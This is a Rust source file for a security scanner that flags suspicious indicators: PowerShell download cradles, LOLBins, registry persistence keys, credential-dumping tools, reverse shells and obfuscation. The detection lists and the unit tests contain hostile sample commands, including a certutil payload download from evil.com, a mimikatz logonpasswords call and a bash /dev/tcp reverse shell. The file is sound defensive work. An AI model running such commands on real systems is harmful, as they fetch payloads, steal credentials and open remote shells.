//! String pattern detector for behavioral indicators

use crate::behavior::types::{BehaviorFinding, MitreTechnique, Severity};

/// Scans content for known suspicious indicators
pub struct IndicatorScanner;

impl IndicatorScanner {
    pub fn new() -> Self {
        Self
    }

    /// Scan content for behavioral indicators
    pub fn scan(&self, content: &str) -> Vec<BehaviorFinding> {
        let mut findings = Vec::new();
        let lower = content.to_lowercase();

        // ─── PowerShell Indicators ─────────────────────────────────────
        let ps_patterns = [
            (
                "Invoke-WebRequest",
                Severity::High,
                "PowerShell web request",
            ),
            (
                "Invoke-Expression",
                Severity::High,
                "PowerShell expression execution",
            ),
            (
                "Invoke-RestMethod",
                Severity::High,
                "PowerShell REST API call",
            ),
            (
                "DownloadString",
                Severity::High,
                "PowerShell string download",
            ),
            (
                "Net.WebClient",
                Severity::High,
                "PowerShell WebClient usage",
            ),
            (
                "[System.Net.WebRequest]",
                Severity::High,
                "PowerShell WebRequest",
            ),
            (
                "Start-Process",
                Severity::Medium,
                "PowerShell process start",
            ),
            ("New-Object", Severity::Low, "PowerShell object creation"),
            (
                "-EncodedCommand",
                Severity::Critical,
                "Base64 encoded PowerShell",
            ),
            (
                "-enc ",
                Severity::Critical,
                "PowerShell encoded command shorthand",
            ),
            (
                "IEX (",
                Severity::High,
                "PowerShell Invoke-Expression shorthand",
            ),
            (
                "iwr ",
                Severity::Medium,
                "PowerShell Invoke-WebRequest shorthand",
            ),
            (
                "irm ",
                Severity::Medium,
                "PowerShell Invoke-RestMethod shorthand",
            ),
        ];

        for (pattern, severity, desc) in &ps_patterns {
            if lower.contains(&pattern.to_lowercase()) {
                findings.push(
                    BehaviorFinding::new(desc, *severity, "indicator")
                        .with_technique(MitreTechnique::powershell())
                        .with_evidence(pattern)
                        .with_confidence(match severity {
                            Severity::Critical => 90,
                            Severity::High => 80,
                            Severity::Medium => 60,
                            _ => 40,
                        }),
                );
            }
        }

        // ─── Command Execution Indicators ──────────────────────────────
        let cmd_patterns = [
            ("cmd.exe", Severity::High, "Windows command shell"),
            ("cmd /c", Severity::High, "Command execution via cmd"),
            (
                "cmd /k",
                Severity::Medium,
                "Command execution (keep window)",
            ),
            ("/bin/sh", Severity::Medium, "Unix shell execution"),
            ("/bin/bash", Severity::Medium, "Bash shell execution"),
            ("exec(", Severity::Medium, "Process execution"),
            ("system(", Severity::High, "System command execution"),
            ("popen(", Severity::Medium, "Pipe-open command execution"),
            (
                "Runtime.getRuntime().exec",
                Severity::High,
                "Java runtime execution",
            ),
            ("os.system(", Severity::High, "Python system command"),
            ("subprocess.call", Severity::Medium, "Python subprocess"),
            (
                "subprocess.Popen",
                Severity::Medium,
                "Python subprocess Popen",
            ),
        ];

        for (pattern, severity, desc) in &cmd_patterns {
            if lower.contains(&pattern.to_lowercase()) {
                findings.push(
                    BehaviorFinding::new(desc, *severity, "indicator")
                        .with_technique(MitreTechnique::cmd_execution())
                        .with_evidence(pattern),
                );
            }
        }

        // ─── Living Off The Land Binaries ──────────────────────────────
        let lolbin_patterns = [
            (
                "certutil",
                Severity::High,
                "CertUtil binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "bitsadmin",
                Severity::High,
                "BITSAdmin binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "regsvr32",
                Severity::High,
                "RegSvr32 binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "rundll32",
                Severity::High,
                "Rundll32 binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "mshta",
                Severity::High,
                "MSHTA binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "wmic",
                Severity::Medium,
                "WMIC binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "msbuild",
                Severity::High,
                "MSBuild binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "installutil",
                Severity::High,
                "InstallUtil binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "cscript",
                Severity::Medium,
                "CScript binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
            (
                "wscript",
                Severity::Medium,
                "WScript binary abuse",
                MitreTechnique::living_off_the_land(),
            ),
        ];

        for (pattern, severity, desc, technique) in &lolbin_patterns {
            if lower.contains(&pattern.to_lowercase()) {
                findings.push(
                    BehaviorFinding::new(desc, *severity, "indicator")
                        .with_technique(technique.clone())
                        .with_evidence(pattern),
                );
            }
        }

        // ─── Registry Persistence Indicators ───────────────────────────
        let reg_patterns = [
            (
                "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                Severity::High,
                "Registry run key (HKLM)",
            ),
            (
                "HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                Severity::High,
                "Registry run key (HKCU)",
            ),
            (
                "CurrentVersion\\RunOnce",
                Severity::High,
                "Registry RunOnce key",
            ),
            ("reg add", Severity::Medium, "Registry modification"),
            (
                "New-ItemProperty",
                Severity::Medium,
                "PowerShell registry modification",
            ),
            (
                "Set-ItemProperty",
                Severity::Medium,
                "PowerShell registry set",
            ),
        ];

        for (pattern, severity, desc) in &reg_patterns {
            if lower.contains(&pattern.to_lowercase()) {
                findings.push(
                    BehaviorFinding::new(desc, *severity, "indicator")
                        .with_technique(MitreTechnique::registry_run_keys())
                        .with_evidence(pattern),
                );
            }
        }

        // ─── Credential Access Indicators ──────────────────────────────
        let cred_patterns = [
            ("mimikatz", Severity::Critical, "Mimikatz credential tool"),
            ("lsass", Severity::High, "LSASS process access"),
            ("sekurlsa", Severity::Critical, "Mimikatz sekurlsa module"),
            ("procdump", Severity::High, "ProcDump credential dumping"),
            ("sam database", Severity::High, "SAM database access"),
            ("ntds.dit", Severity::Critical, "NTDS.dit access"),
            ("klist", Severity::Medium, "Kerberos ticket enumeration"),
            ("Rubeus", Severity::Critical, "Rubeus Kerberos tool"),
        ];

        for (pattern, severity, desc) in &cred_patterns {
            if lower.contains(&pattern.to_lowercase()) {
                findings.push(
                    BehaviorFinding::new(desc, *severity, "indicator")
                        .with_technique(MitreTechnique::credential_dumping())
                        .with_evidence(pattern),
                );
            }
        }

        // ─── Network Indicators ────────────────────────────────────────
        let net_patterns = [
            ("nc -e", Severity::High, "Netcat reverse shell"),
            ("ncat -e", Severity::High, "Ncat reverse shell"),
            (
                "bash -i >& /dev/tcp",
                Severity::Critical,
                "Bash reverse shell",
            ),
            ("/dev/tcp/", Severity::High, "TCP device file access"),
            ("wget http", Severity::Medium, "Wget download"),
            ("curl http", Severity::Low, "Curl download"),
            (
                "powershell -nop -w hidden",
                Severity::Critical,
                "Hidden PowerShell",
            ),
            (
                "-windowstyle hidden",
                Severity::High,
                "Hidden window execution",
            ),
        ];

        for (pattern, severity, desc) in &net_patterns {
            if lower.contains(&pattern.to_lowercase()) {
                findings.push(
                    BehaviorFinding::new(desc, *severity, "indicator")
                        .with_technique(MitreTechnique::network_scanning())
                        .with_evidence(pattern),
                );
            }
        }

        // ─── Obfuscation Indicators ────────────────────────────────────
        if self.detect_obfuscation(content) {
            findings.push(
                BehaviorFinding::new("Obfuscated content detected", Severity::Medium, "indicator")
                    .with_technique(MitreTechnique::obfuscated_files())
                    .with_confidence(60),
            );
        }

        findings
    }

    /// Detect obfuscation patterns
    fn detect_obfuscation(&self, content: &str) -> bool {
        let lower = content.to_lowercase();

        // Base64 encoded content
        let base64_pattern = regex_lite::Regex::new(r"[A-Za-z0-9+/]{40,}={0,2}").unwrap();
        if base64_pattern.is_match(content) {
            return true;
        }

        // Hex-encoded strings
        let hex_pattern = regex_lite::Regex::new(r"(\\x[0-9a-fA-F]{2}){10,}").unwrap();
        if hex_pattern.is_match(content) {
            return true;
        }

        // String concatenation obfuscation
        if lower.contains("\" + \"") && lower.contains("powershell") {
            return true;
        }

        // Character code obfuscation
        let char_pattern = regex_lite::Regex::new(r"([Cc]hr\(\d+\)\+?){5,}").unwrap();
        if char_pattern.is_match(content) {
            return true;
        }

        false
    }
}

impl Default for IndicatorScanner {
    fn default() -> Self {
        Self::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_detect_powershell() {
        let scanner = IndicatorScanner::new();
        let findings = scanner.scan("powershell -EncodedCommand SQBFAFgA");
        assert!(!findings.is_empty());
        assert!(findings.iter().any(|f| f.description.contains("encoded")));
    }

    #[test]
    fn test_detect_lolbins() {
        let scanner = IndicatorScanner::new();
        let findings = scanner.scan("certutil -urlcache -split -f http://evil.com/payload.exe");
        assert!(!findings.is_empty());
        assert!(findings.iter().any(|f| f.description.contains("CertUtil")));
    }

    #[test]
    fn test_detect_credentials() {
        let scanner = IndicatorScanner::new();
        let findings = scanner.scan("mimikatz sekurlsa::logonpasswords");
        assert!(!findings.is_empty());
        assert!(findings.iter().any(|f| f.severity == Severity::Critical));
    }

    #[test]
    fn test_no_false_positives() {
        let scanner = IndicatorScanner::new();
        let findings = scanner.scan("This is a normal text file with no suspicious content.");
        assert!(findings.is_empty());
    }

    #[test]
    fn test_detect_reverse_shell() {
        let scanner = IndicatorScanner::new();
        let findings = scanner.scan("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
        assert!(!findings.is_empty());
        assert!(findings.iter().any(|f| f.severity == Severity::Critical));
    }
}
